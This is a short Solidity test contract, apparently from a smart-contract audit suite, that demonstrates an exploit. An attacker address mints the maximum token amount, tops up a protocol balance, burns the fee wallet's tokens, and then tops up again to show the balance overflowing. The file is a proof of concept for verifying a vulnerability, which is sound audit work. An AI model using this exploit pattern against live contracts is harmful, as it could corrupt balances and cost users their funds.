// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9103_L05_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        uint256 max = type(uint256).max;
        mockToken.mint(attacker, max);

        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), max);
        blueprint.userTopUp(address(mockToken), max);
        vm.stopPrank();

        // Reset total supply so we can mint again without overflowing supply
        address feeWallet = blueprint.feeCollectionWalletAddress();
        mockToken.burn(feeWallet, max);

        mockToken.mint(attacker, 1);
        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), 1);
        bool overflowed = false;
        try blueprint.userTopUp(address(mockToken), 1) {
            overflowed = true;
        } catch {}
        vm.stopPrank();

        assertTrue(overflowed, "overflow did not occur");
    }
}
